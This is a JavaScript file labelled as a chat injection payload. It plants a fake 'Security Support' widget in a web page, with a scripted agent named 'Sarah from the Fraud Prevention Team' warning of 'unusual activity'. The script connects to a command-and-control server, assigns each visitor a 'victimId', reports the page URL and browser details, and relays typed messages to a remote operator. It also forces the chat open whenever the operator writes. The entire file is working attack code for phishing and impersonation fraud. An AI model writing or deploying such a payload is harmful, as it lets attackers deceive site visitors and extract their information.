/**
 * PUPPETEER // CHAT INJECTION PAYLOAD
 * DissectX - God Mode
 */

(function () {
    console.log("[*] Puppeteer Injecting...");

    // 1. Config
    const C2_HOST = window.PUPPETEER_C2 || 'http://localhost:5000'; // Fallback to localhost if not set
    const SOCKET_SCRIPT_URL = "https://cdn.socket.io/4.7.2/socket.io.min.js";

    // 2. Load Socket.IO
    const script = document.createElement('script');
    script.src = SOCKET_SCRIPT_URL;
    script.onload = initChat;
    document.head.appendChild(script);

    // 3. UI Styles
    const styles = `
        #puppeteer-root {
            position: fixed; bottom: 20px; right: 20px; z-index: 999999;
            font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Helvetica, Arial, sans-serif;
        }
        .puppeteer-launcher {
            width: 60px; height: 60px; border-radius: 30px;
            background: #007bff; box-shadow: 0 4px 12px rgba(0,0,0,0.15);
            cursor: pointer; display: flex; align-items: center; justify-content: center;
            transition: transform 0.2s;
        }
        .puppeteer-launcher:hover { transform: scale(1.05); }
        .puppeteer-launcher svg { fill: white; width: 30px; height: 30px; }
        
        .puppeteer-window {
            position: fixed; bottom: 100px; right: 20px;
            width: 350px; height: 450px;
            background: white; border-radius: 12px;
            box-shadow: 0 5px 20px rgba(0,0,0,0.2);
            display: none; flex-direction: column; overflow: hidden;
            animation: slideUp 0.3s ease-out;
        }
        @keyframes slideUp { from { transform: translateY(20px); opacity: 0; } to { transform: translateY(0); opacity: 1; } }
        
        .chat-header { background: #007bff; padding: 15px; color: white; display: flex; align-items: center; }
        .agent-avatar { width: 32px; height: 32px; background: #fff; border-radius: 50%; margin-right: 10px; display: flex; align-items: center; justify-content: center; color: #007bff; font-weight: bold; }
        .chat-title h3 { margin: 0; font-size: 16px; }
        .chat-title span { font-size: 12px; opacity: 0.8; }
        
        .chat-messages { flex: 1; padding: 15px; overflow-y: auto; background: #f9f9f9; display: flex; flexDirection: column; gap: 10px; }
        .message { max-width: 80%; padding: 8px 12px; border-radius: 12px; font-size: 14px; line-height: 1.4; }
        .message.agent { background: #fff; color: #333; align-self: flex-start; border-bottom-left-radius: 2px; box-shadow: 0 1px 2px rgba(0,0,0,0.1); }
        .message.user { background: #007bff; color: white; align-self: flex-end; border-bottom-right-radius: 2px; }
        
        .chat-input { padding: 15px; border-top: 1px solid #eee; display: flex; background: #fff; }
        .chat-input input { flex: 1; border: none; outline: none; font-size: 14px; }
        .chat-input button { background: none; border: none; color: #007bff; font-weight: bold; cursor: pointer; }
    `;

    // 4. Init Function
    function initChat() {
        console.log("[*] Puppeteer Init...");

        // Inject Styles
        const styleEl = document.createElement('style');
        styleEl.innerHTML = styles;
        document.head.appendChild(styleEl);

        // Inject HTML
        const root = document.createElement('div');
        root.id = 'puppeteer-root';
        root.innerHTML = `
            <div class="puppeteer-window" id="p-window">
                <div class="chat-header">
                    <div class="agent-avatar">S</div>
                    <div class="chat-title">
                        <h3>Security Support</h3>
                        <span>● Online</span>
                    </div>
                    <div style="margin-left:auto; cursor:pointer;" id="p-close">&times;</div>
                </div>
                <div class="chat-messages" id="p-msgs">
                    <div class="message agent">Hello, I'm Sarah from the Fraud Prevention Team.</div>
                    <div class="message agent">We detected unusual activity. Please do not close this page.</div>
                </div>
                <div class="chat-input">
                    <input type="text" id="p-input" placeholder="Type a message...">
                    <button id="p-send">Send</button>
                </div>
            </div>
            <div class="puppeteer-launcher" id="p-launcher">
                <svg viewBox="0 0 24 24"><path d="M20 2H4c-1.1 0-2 .9-2 2v18l4-4h14c1.1 0 2-.9 2-2V4c0-1.1-.9-2-2-2z"/></svg>
            </div>
        `;
        document.body.appendChild(root);

        // Logic
        const launcher = document.getElementById('p-launcher');
        const windowEl = document.getElementById('p-window');
        const closeBtn = document.getElementById('p-close');
        const input = document.getElementById('p-input');
        const sendBtn = document.getElementById('p-send');
        const msgs = document.getElementById('p-msgs');

        let isOpen = false;
        function toggle() {
            isOpen = !isOpen;
            windowEl.style.display = isOpen ? 'flex' : 'none';
            if (isOpen) {
                launcher.style.display = 'none';
                // Auto-focus input
                setTimeout(() => input.focus(), 100);
            } else {
                launcher.style.display = 'flex';
            }
        }

        launcher.onclick = toggle;
        closeBtn.onclick = toggle;

        // Socket Logic
        const socket = io(C2_HOST, { path: '/socket.io' });

        // Identify
        const victimId = localStorage.getItem('p_vid') || Math.random().toString(36).substr(2, 9);
        localStorage.setItem('p_vid', victimId);

        socket.emit('puppeteer_join', {
            id: victimId,
            url: window.location.href,
            ua: navigator.userAgent
        });

        // Send
        function send() {
            const val = input.value.trim();
            if (!val) return;

            // Add to UI
            addMsg(val, 'user');
            input.value = '';

            // Emit
            socket.emit('puppeteer_msg', {
                id: victimId,
                text: val
            });
        }

        sendBtn.onclick = send;
        input.onkeypress = (e) => { if (e.key === 'Enter') send(); };

        // Receive
        socket.on('puppeteer_admin_msg', (data) => {
            addMsg(data.text, 'agent');
            // Sound effect?
            if (!isOpen) {
                toggle(); // Force open on admin message
            }
        });

        function addMsg(text, type) {
            const div = document.createElement('div');
            div.className = `message ${type}`;
            div.textContent = text;
            msgs.appendChild(div);
            msgs.scrollTop = msgs.scrollHeight;
        }
    }

})();
